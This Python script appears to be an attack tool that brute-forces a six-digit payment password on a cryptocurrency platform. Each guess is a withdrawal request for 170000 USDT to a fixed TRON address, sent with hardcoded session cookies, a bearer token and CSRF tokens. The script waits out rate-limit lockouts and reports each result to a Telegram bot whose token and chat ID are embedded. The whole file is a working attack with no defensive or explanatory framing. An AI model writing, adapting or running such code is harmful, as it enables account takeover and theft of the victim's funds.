import requests
import random
import json
import time
import sys
    
def genKey():
    number = random.randint(100000, 999999)
    return str(number)

def getKeysFile(filename):
    try:
        with open(filename, 'r') as file:
            return file.read().split()
    except Exception as e:
        raise(e)

def checkTime(startTime, limit):
    nowTime = time.time()
    total = nowTime - startTime
    if total >= limit: return True
    return False


def telegram(result:str):
    TOKEN = "9132282870:AAFz--gpUm2xp3DadDq1Liw_nBHbh83TiE8"
    CHAT_ID = "7392182547"

    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"

    data = {
        "chat_id": CHAT_ID,
        "text": result
    }

    response = requests.post(url, data=data)

def withdrawal(passkey: str):
    try:
        url = "https://ethu.cc/api/v1/withdrawal/apply"

        payload = {
            "network": "tron",
            "to_address": "TQ4yq5QTnKQmzrNSnDpsk1HgfwLgqbYonQ",
            "amount_usdt": "170000",
            "payment_password": passkey
        }

        headers = {
            "Cookie": "XSRF-TOKEN=SGp4Ia3icAVDXcqbXVWI39BLZMR16eZQLifywR6f; laravel_session=eyJpdiI6Ilp2VWZzRmtMeHhCbjR3OC9Bem9BQnc9PSIsInZhbHVlIjoiQm03MGhnYzNodmtWOFRXcGlhYzJSMzFnK0JyUGkvVzJhYytrbGFaVWg3YU5uMkJ2TnRhL3ZjT1YxZGQwUndOVzNPMEZHV2FzK0o2c0xIQmNLd2VkUzM2bWJYZlhyVE8wWkM3dDVPZ1UyZVFEMHltRXZ6R1RCdnhMNFhxeVphMEMiLCJtYWMiOiIxNzNlNWE1OTVhOWQzMjRmNWU1ZDljMDYwNTlhMmM4NGY3MGFlYjIxZmRhOWJmM2JhMDAyMWNlZTljNGU5MWUxIiwidGFnIjoiIn0%3D; XSRF-TOKEN=SGp4Ia3icAVDXcqbXVWI39BLZMR16eZQLifywR6f; laravel_session=eyJpdiI6Im8wVmNHNHFTbTdRcXFoZ2xmKzRhd2c9PSIsInZhbHVlIjoiSmVlM2E5YS9tMU9wb2t3QXJyRWV5dkdkUkNHaUJUR3lEK2hYSnBtQnFhSG80UXpkcVhLdjBBZU9FY2xOUUNhWUVCTVRrVHk3MU9QUG50cFVlRzB6R2dXcWx3UEIwZzE0UEw2QzNKODUxMzhyaGxLZklRYzZPNjByd2JzWWl1SDQiLCJtYWMiOiJiNjdmYzhlZTQzMjU1OGI1MDlkMjE3NmIzZDBmYzQxMmU2ZjBhMTVhNjFmMmM1NWY4YzY3MzE0OGIxNGNmOGYxIiwidGFnIjoiIn0%3D",
            "authorization": "Bearer 7810|7eous8Z76YD92cnPBohSU9U6jMIGZipold0gvFZR1e5f8578",
            "x-csrf-token": "SGp4Ia3icAVDXcqbXVWI39BLZMR16eZQLifywR6f",
            "x-device-fingerprint": "a529a6cda79bff82776b0ee4f434cffd",
            "x-xsrf-token": "SGp4Ia3icAVDXcqbXVWI39BLZMR16eZQLifywR6f",
            "Content-Type": "application/json",
            "referer": "https://ethu.cc/app/withdrawal",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        }

        response = requests.post(
            url,
            json=payload,
            headers=headers
        )
        print(f"{response.text} {passkey}")
        return json.loads(response.text)["message"]
    except Exception as e:
        return "auth.errors.paymentPasswordLocked"

def isNotExistKey(key, keys: set):
    if keys is None or key not in keys: return True
    return False

def addKey(key, keys: set):

    if keys is None: keys = {key}
    else: keys.add(key)

def run(key, keys, req: list):
    if isNotExistKey(key, keys):
        msg = withdrawal(key)
        req[1] = time.time()
        err = ("auth.errors.paymentPasswordLocked", "Too Many Attempts.")
        if msg == err[0] or msg == err[1]: 
            req[0] = 5 * 60
            return True
        else:
            req[0] = 0
            addKey(key, keys)
            telegram(f"{msg} {key}")
            return False

keys = set()
req = [0, time.time()] #[limit, startTime]

if len(sys.argv) == 2:
    try:
        keysfile = getKeysFile(sys.argv[1])
        i = 0
        while(i < len(keysfile)):
            if checkTime(req[1], req[0]):
                lock = run(keysfile[i], keys, req)
                if not lock: i += 1
    except Exception as e:
        print(e)